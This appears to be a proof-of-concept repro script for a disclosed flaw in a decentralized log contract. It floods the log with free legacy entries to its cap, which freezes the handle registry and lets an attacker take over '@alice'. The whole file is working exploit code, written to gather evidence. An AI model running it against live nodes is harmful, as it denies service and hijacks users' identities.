// Repro: shared (non-evicting) log fill with FREE legacy entries -> oracle/attestation freeze.
//
// log-contract `merge_at` refuses every update once a non-evicting log holds MAX_ENTRIES (10 000).
// The design comment says the flood "costs" 12-bit PoW per v2 entry, but legacy v1 entries
// (no `v`) are still accepted for NEW entries and need only an Ed25519 signature (no PoW).
//
// Chain shown with the REAL ui/src/wasm/log.wasm on the private node:
//   1. Build `handles` state with 9 998 legacy junk entries + attacker claim (ts=1) + victim claim
//      (ts=now) = 10 000 entries. Direct validate_state -> Valid.
//   2. First PUT to the private node (validate_state only) -> stored.
//   3. Oracle planner (real shared/handles.js) picks the victim post-bootstrap, signs `handle_attest`;
//      update_state REJECTS it with `log is full`.
//   4. Clients fold the state as it is: no attestation -> Tier 2 by self-reported ts -> attacker (ts=1)
//      owns @alice. The handles registry is frozen: no new claims, no new attestations.
// Also checks 10 001 entries -> Invalid, and v2 without PoW -> Invalid (control).
import {
  keypair,
  WASM,
  APP,
  MAX_LOG_ENTRIES,
  POW_BITS,
  logParams,
  logStateBytes,
  makeLogEntryLegacy,
  makeLogEntryV2,
  validateState,
  stateSlot,
  grind,
  logMsg2Of,
  saveArtifact,
  nodePut,
  nodeUpdate,
  nodeGet,
  instanceId,
  ATTESTER_PK,
  powBits,
} from "./lib.mjs";
import { planHandleAttestations, foldHandles } from "/home/maciej/radica/shared/handles.js";

const N = Number(process.env.FILL_N ?? MAX_LOG_ENTRIES);
const LOG = process.env.FILL_LOG ?? "handles";
const evidence = { title: "Shared-log fill with free legacy entries freezes a non-evicting log", wasm: WASM.log, target: LOG, N, MAX_LOG_ENTRIES, POW_BITS };
const t0 = Date.now();

const attacker = keypair(Buffer.alloc(32, 0x61));
const victim = keypair(Buffer.alloc(32, 0x62));
const attester = keypair(Buffer.alloc(32, 0x63)); // test oracle key; production oracle key is ATTESTER_PK
const handle = "alice";
const now = Date.now();
const victimTs = now - 1000;
const attackerClaimTs = 1;

const attackerClaim = makeLogEntryV2(attacker, LOG, { type: "handle_claim", handle }, attackerClaimTs, { id: stateSlot("handle_claim", "") });
const victimClaim = makeLogEntryV2(victim, LOG, { type: "handle_claim", handle }, victimTs, { id: stateSlot("handle_claim", "") });

// Free legacy junk: unique author:id per entry, no PoW, only an Ed25519 signature over the v1 message.
const junk = [];
for (let i = 0; i < N - 2; i++) {
  junk.push(makeLogEntryLegacy(attacker, LOG, { type: "junk", n: i }, 1_700_000_000_000 + i, { id: `z${String(i).padStart(5, "0")}` }));
}
const claimsAndJunk = [attackerClaim, ...junk, victimClaim];
const tBuild = Date.now() - t0;
const entriesCount = claimsAndJunk.length;

// ---- 1. direct validate_state ----------------------------------------------------------------
const params = Buffer.from(logParams(LOG), "utf8");
const stateBytes = logStateBytes(claimsAndJunk);
const valFull = validateState(WASM.log, params, stateBytes);
// 10 001 entries: victim claim + oracle attestation pushed over the cap
const plan = planHandleAttestations({
  entries: claimsAndJunk,
  attesterPk: attester.pkHex,
  issuers: [attester.pkHex],
  state: { bootstrapped: true, firstSeen: {} },
  now,
});
const attBody = plan.toPublish[0];
const attId = stateSlot("handle_attest", attBody.owner);
const attMsgOf = logMsg2Of(LOG, APP, attester.pkHex, attId, now + 1, JSON.stringify(attBody));
const attNonce = grind(attMsgOf, 0, POW_BITS);
const attEntry = { author: attester.pkHex, id: attId, ts: now + 1, body: JSON.stringify(attBody), sig: attester.sign(attMsgOf(attNonce)), v: 2, nonce: attNonce };
const valOver = validateState(WASM.log, params, logStateBytes([...claimsAndJunk, attEntry]));
// Controls: a v2 non-owner entry with nonce 0 (no PoW) after grinding a message that clears 12 bits is hard;
// instead take the victim claim and strip its PoW (nonce=0, signature recomputed over the nonce=0 message);
// pick a body/timestamp whose nonce=0 message has <12 bits. Simplify: use the attester claim (nonce ground) -
// recompute with v2 and no PoW grinding: sign message for a ts chosen so powBits < 12.
function v2NoPowEntry(kp, ts) {
  const body = JSON.stringify({ type: "handle_claim", handle: "nopow" });
  const id = stateSlot("handle_claim", "");
  for (let t = ts; t < ts + 1000; t++) {
    const msgOf = logMsg2Of(LOG, APP, kp.pkHex, id, t, body);
    if (powBits(msgOf(0)) < POW_BITS) return { author: kp.pkHex, id, ts: t, body, sig: kp.sign(msgOf(0)), v: 2, nonce: 0 };
  }
  throw new Error("could not find a ts without PoW (unexpected)");
}
const noPow = v2NoPowEntry(attacker, now + 50_000);
const valNoPow = validateState(WASM.log, params, logStateBytes([noPow]));

// ---- 2. planner picks the victim, but the attestation cannot be published -------------------
const foldedNoAttest = foldHandles(claimsAndJunk, [ATTESTER_PK, attester.pkHex]);
const plannerWinner = attBody?.owner ?? null;

evidence.direct_wasm = {
  entries: entriesCount,
  state_bytes: stateBytes.length,
  validate_10000_valid: valFull,
  validate_10001_with_attestation: valOver,
  control_v2_without_pow_valid: valNoPow,
  build_ms: tBuild,
};
evidence.planner = {
  post_bootstrap: { victim_claim_ts: victimTs, attacker_claim_ts: attackerClaimTs, now },
  planner_toPublish: plan.toPublish,
  planner_would_attest: plannerWinner === victim.pkHex ? "victim" : plannerWinner === attacker.pkHex ? "attacker" : plannerWinner,
  fold_without_attestation: {
    byHandle: Object.fromEntries(foldedNoAttest.byHandle),
    byPubkey: Object.fromEntries(foldedNoAttest.byPubkey),
    winner: foldedNoAttest.byHandle.get(handle) === attacker.pkHex ? "attacker" : foldedNoAttest.byHandle.get(handle) === victim.pkHex ? "victim" : foldedNoAttest.byHandle.get(handle) ?? null,
  },
};

// ---- 3. real node: PUT the 10 000-entry state, then try to publish the attestation ----------
{
  const key = instanceId(WASM.log, params);
  const put = nodePut(WASM.log, params, stateBytes);
  const get1 = nodeGet(key);

  // attestation-only delta
  const attDelta = logStateBytes([attEntry]);
  const updAtt = nodeUpdate(key, attDelta);

  // a legitimate new claim by a third user
  const third = keypair(Buffer.alloc(32, 0x64));
  const newClaim = makeLogEntryV2(third, LOG, { type: "handle_claim", handle: "bob" }, now, { id: stateSlot("handle_claim", "") });
  const updNewClaim = nodeUpdate(key, logStateBytes([newClaim]));

  const get2 = nodeGet(key);
  const state2 = get2.exists ? JSON.parse(get2.bytes.toString("utf8")) : null;
  evidence.node = {
    key,
    put: { status: put.status, key_printed: put.printedKey, stdout_tail: put.stdout.trim().split("\n").slice(-2).join("\n"), stderr: put.stderr.trim().slice(-400) },
    get_after_put: { exists: get1.exists, bytes: get1.bytes?.length ?? null, entry_count: get1.exists ? Object.keys(JSON.parse(get1.bytes.toString("utf8")).entries ?? {}).length : null },
    update_attestation: { status: updAtt.status, stdout_tail: updAtt.stdout.trim().split("\n").slice(-2).join("\n"), stderr: updAtt.stderr.trim().slice(-500) },
    update_new_claim_bob: { status: updNewClaim.status, stdout_tail: updNewClaim.stdout.trim().split("\n").slice(-2).join("\n"), stderr: updNewClaim.stderr.trim().slice(-500) },
    state_after_updates: state2 ? { entry_count: Object.keys(state2.entries ?? {}).length, has_attestation: Object.keys(state2.entries ?? {}).some((k) => k.includes("handle_attest")), has_bob: Object.keys(state2.entries ?? {}).some((k) => JSON.parse(state2.entries[k].body).handle === "bob") } : null,
    state_after_sha256: get2.bytes ? (await import("node:crypto")).createHash("sha256").update(get2.bytes).digest("hex") : null,
  };
}

evidence.summary = {
  fill_cost: "Ed25519 signatures only, no PoW (legacy v1 entries are accepted for new writes)",
  handles_log_frozen: evidence.node?.update_attestation?.status !== 0 && evidence.node?.update_new_claim_bob?.status !== 0,
  oracle_cannot_attest: /log is full/i.test(evidence.node?.update_attestation?.stderr ?? ""),
  new_claim_blocked: /log is full/i.test(evidence.node?.update_new_claim_bob?.stderr ?? ""),
  clients_fall_back_to_tier2_owner: evidence.planner.fold_without_attestation.winner,
};
const out = saveArtifact("shared-log-fill.json", evidence);
console.log("saved", out);
console.log(JSON.stringify({
  direct: { valid_10000: valFull.valid, valid_10001: valOver.valid, v2_no_pow_valid: valNoPow.valid },
  planner: evidence.planner.planner_would_attest,
  fold_without_attestation: evidence.planner.fold_without_attestation,
  node: {
    put_status: evidence.node.put.status,
    get_after_put: evidence.node.get_after_put,
    update_attestation_status: evidence.node.update_attestation.status,
    update_attestation_err: evidence.node.update_attestation.stderr.trim().slice(-200),
    update_new_claim_status: evidence.node.update_new_claim_bob.status,
    update_new_claim_err: evidence.node.update_new_claim_bob.stderr.trim().slice(-200),
    state_after: evidence.node.state_after_updates,
  },
  summary: evidence.summary,
}, null, 2));
